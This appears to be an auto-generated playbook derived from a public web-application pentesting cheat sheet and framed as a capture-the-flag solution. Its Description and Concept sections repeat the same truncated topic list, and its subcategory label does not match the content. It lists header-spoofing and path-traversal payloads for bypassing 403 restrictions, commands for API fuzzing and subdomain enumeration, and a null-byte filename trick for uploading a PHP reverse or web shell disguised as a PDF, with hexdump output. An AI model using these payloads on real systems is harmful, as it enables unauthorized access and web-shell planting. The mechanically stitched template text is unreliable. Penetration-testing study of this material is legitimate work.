# Web Application Analysis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-110BA0218629B47F`
> Repository: 0xsyr0/Awesome-Cybersecurity-Handbooks
> Original path: handbooks/03_web_application_analysis.md
> Source: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/03_web_application_analysis.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

2FA Bypass Techniques 403 Bypass Application Programming Interface (API) Arjun Asset Discovery Burp Suite Bypassing File Upload Restrictions cadaver Command Injection commix Common File Extensions curl davtest DirBuster Directory Traversal Attack dirsearch DNS Smuggling DS_Walk Favicon feroxbuster ffuf Flask-Unsign gf GitHub GitTools GIXY Gobuster gron Gxss hakcheckurl Hakrawler Host Header Regex Bypass HTML Injection HTTP Request Methods HTTP Request Smuggling / HTTP Desync Attack httprobe httpx Interactsh JavaScript Jenkins jsleak JWT_Tool Kiterunner kxss Kyubi Leaky Paths Local File Inclusion (LFI) Lodash Log Poisoning Magic Bytes mitmproxy Next.js ngrok OpenSSL PadBuster PDF PHP Inclusio

## Concept

2FA Bypass Techniques 403 Bypass Application Programming Interface (API) Arjun Asset Discovery Burp Suite Bypassing File Upload Restrictions cadaver Command Injection commix Common File Extensions curl davtest DirBuster Directory Traversal Attack dirsearch DNS Smuggling DS_Walk Favicon feroxbuster ffuf Flask-Unsign gf GitHub GitTools GIXY Gobuster gron Gxss hakcheckurl Hakrawler Host Header Regex Bypass HTML Injection HTTP Request Methods HTTP Request Smuggling / HTTP Desync Attack httprobe httpx Interactsh JavaScript Jenkins jsleak JWT_Tool Kiterunner kxss Kyubi Leaky Paths Local File Inclusion (LFI) Lodash Log Poisoning Magic Bytes mitmproxy Next.js ngrok OpenSSL PadBuster PDF PHP Inclusio

## Objective

Reproduce the documented solution for Web Application Analysis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP Header Payload
- Bypass List
- Bypass List (command 2)
- Automation using ffuf

## Tools

gobuster, ffuf, feroxbuster, dirb, burpsuite, sqlmap, curl, wget, netcat, python, strings, file, openssl, git, docker, subfinder

## Phases

### analysis: HTTP Header Payload

Perform the documented HTTP Header Payload step.

```bash
curl -I http:// -H "X-Client-IP: 127.0.0.1"
curl -I http:// -H "X-CLIENT-IP: 127.0.0.1"
curl -I http:// -H "X-Client-Ip: 127.0.0.1"
```

### exploitation: Bypass List

Perform the documented Bypass List step.

```bash
https:///admin/password/edit
```

### exploitation: Bypass List (command 2)

Perform the documented Bypass List step.

```bash
?
??
&
3
#
%
/
/.. ;/
../
.. /
..%2f
\..\.\
.././
%20
%09
%00
%3f
%26
%23
..%00/
..%0d/
..%5c
..%ff/
%2e%2e%2f
.%2e/
;.json
.json
```

### analysis: Automation using ffuf

Perform the documented Automation using ffuf step.

```bash
ffuf -w /PATH/TO/WORDLIST/ -u http:///api/v2/FUZZ -H 'Authorization: Bearer ' -mc 401,403,405,415,200
```

### enumeration: Manual Enumeration

Perform the documented Manual Enumeration step.

```bash
curl -ik http:///api/v2/list -X OPTIONS -H 'Authorization: Bearer '
curl -ik http:///api/v2/list -X POST -H 'Authorization: Bearer '
curl -ik http:///api/v2/list -X POST -H 'Authorization: Bearer ' -H 'Content-Type: application/json' -d '{"title":"test123"}'
curl -ik http:///api/v2/list -X POST -H 'Authorization: Bearer ' -H 'Content-Type: application/json' -d '{"title":"test123","body":"test123"}'
curl -ik http:///api/v2/list -X POST -H 'Authorization: Bearer ' -H 'Content-Type: application/json' -d '{"title":"test123","body":"test123"}'
```

### analysis: Arjun

https://github.com/s0md3v/Arjun

```bash
arjun -u 
arjun -u  -m
```

**Expected:** $ pipx install arjun

### recon: Asset Discovery

Perform the documented Asset Discovery step.

```bash
curl -s -k "https://jldc.me/anubis/subdomains/example.com" | grep -Po "((http|https):\/\/)?(([\w.-]*)\.([\w]*)\.([A-z]))\w+" | sed '/^\./d'
```

### analysis: Shortcuts

Perform the documented Shortcuts step.

```bash
Ctrl+r          // Sending request to repeater
Ctrl+i          // Sending request to intruder
Ctrl+Shift+b    // base64 encoding
Ctrl+Shift+u    // URL decoding
```

### analysis: Tweaks

Burp Suite > Proxy > Proxy settings > TLS pass through

```bash
.*\.google\.com
.*\.gstatic\.com
.*\.mozilla\.com
.*\.googleapis\.com
.*\.pki\.google\.com
```

### analysis: Set Proxy Environment Variables

Perform the documented Set Proxy Environment Variables step.

```bash
export http_proxy=http://localhost:8080
export https_proxy=https://localhost:8080
http_proxy=localhost:8080 https_proxy=localhost:8080
```

### analysis: Filter for SSRF (AutoRepeater)

Perform the documented Filter for SSRF (AutoRepeater) step.

```bash
((?:[a-zA-Z]{1,10}://|//)[^"'/]{1,}\.[a-zA-Z]{2,}[^"']{0,})
```

### exploitation: PDF Upload Filter Bypass

Create a PHP Reverse / Web Shell, name it shell.phpX.pdf and zip it. Open the Zip Archive in your favourite Hex Editor. Replace the X with Null Bytes (00) and save it. After uploading you can remove the space and access the file.

**Expected:** $ touch shell.phpX.pdf
$ zip shell.zip shell.phpX.pdf
...
00000A80  00 01 00 00 00 A4 81 00  00 00 00 73 68 65 6C 6C  ...........shell
00000A90  2E 70 68 70 58 2E 70 64  66 55 54 05 00 03 A3 6F  .phpX.pdfUT....o
...
00000A80  00 01 00 00 00 A4 81 00  00 00 00 73 68 65 6C 6C  ...........shell
00000A90  2E 70 68 70 00 2E 70 64  66 55 54 05 00 03 A3 6F  .php..pdfUT....o

## Source

- Repository: `0xsyr0/Awesome-Cybersecurity-Handbooks`
- Path: `handbooks/03_web_application_analysis.md`
- Commit: `c5672bdd871a4f128abb237eaf677770874d5651`
- URL: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/03_web_application_analysis.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
